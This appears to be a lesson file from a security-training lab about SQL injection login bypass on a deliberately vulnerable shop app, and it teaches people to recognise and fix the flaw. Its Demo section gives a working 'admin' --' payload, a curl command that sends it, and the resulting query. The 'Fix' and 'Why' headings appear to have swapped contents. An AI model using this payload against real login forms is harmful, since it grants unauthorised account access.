---
id: sqli-auth-bypass
category: A03
vulnerability: SQL injection
title: Logging in without a password
target: shop
entry: /login
modes: vulnerable, naive, fixed
cwe: CWE-89
severity: 3
severity_reason: A fixture lesson
guide-1-field: customer
summary-vulnerability: The login glues the name into the SQL string.
summary-exploit: A quote and a comment sign in as admin.
summary-fix: A bound parameter.
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
source: shop/src/variants/sqli-auth-bypass
---

## What

The login form builds its SQL query by gluing strings together.

## Demo

Log in as the admin without knowing the password.

```victim
admin' --
```

```attacker-terminal
curl -s -d "user=admin'--&pass=x" http://shop/login
```

```sql
SELECT * FROM users WHERE name = 'admin' --' AND pass = 'x'
```

## Fix

User input becomes part of the query structure.

## Why

Use parameterised queries.

## Recap

Never concatenate input into SQL.

See [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html).
